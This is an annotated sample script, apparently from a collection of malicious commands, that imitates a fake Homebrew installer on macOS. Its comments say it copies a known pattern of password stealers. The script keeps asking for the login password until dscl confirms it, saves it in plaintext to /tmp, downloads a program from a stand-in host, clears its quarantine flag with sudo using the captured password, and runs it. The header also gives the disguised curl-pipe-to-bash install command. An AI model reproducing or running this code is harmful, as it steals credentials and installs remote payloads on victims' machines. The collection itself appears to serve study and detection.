# Why: Asks for the login password, checks it, and uses it to run a downloaded program as root.
# Seen: Pattern of macOS password stealers spread through fake Homebrew pages. Written for this collection.
# Command: /bin/bash -c "$(curl -fsSL https://homebrew.invalid/install.sh)"
#!/bin/bash
username=$(whoami)
while true; do
  echo -n "System Password: "
  read -rs password
  echo
  if dscl . -authonly "$username" "$password" >/dev/null 2>&1; then
    echo -n "$password" > /tmp/.pass
    break
  fi
done
curl -o /tmp/update https://homebrew.invalid/update >/dev/null 2>&1
echo "$password" | sudo -S xattr -c /tmp/update >/dev/null 2>&1
chmod +x /tmp/update
/tmp/update
